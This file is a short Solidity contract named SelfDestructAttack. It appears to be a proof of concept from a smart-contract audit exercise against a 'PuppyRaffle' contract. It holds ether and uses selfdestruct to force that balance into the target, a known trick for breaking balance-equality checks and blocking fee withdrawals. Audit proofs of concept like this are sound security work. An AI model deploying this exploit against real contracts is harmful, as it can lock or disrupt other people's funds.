// SPDX-License-Identifier: MIT
pragma solidity ^0.7.6;

import {PuppyRaffle} from "../../src/PuppyRaffle.sol";

contract SelfDestructAttack {
    PuppyRaffle puppyRaffle;

    constructor(PuppyRaffle _puppyRaffle) payable {
        puppyRaffle = _puppyRaffle;
    }

    function destroyThisContract() external {
        if (address(this).balance > 0) {
            selfdestruct(payable(address(puppyRaffle)));
        }
    }
}
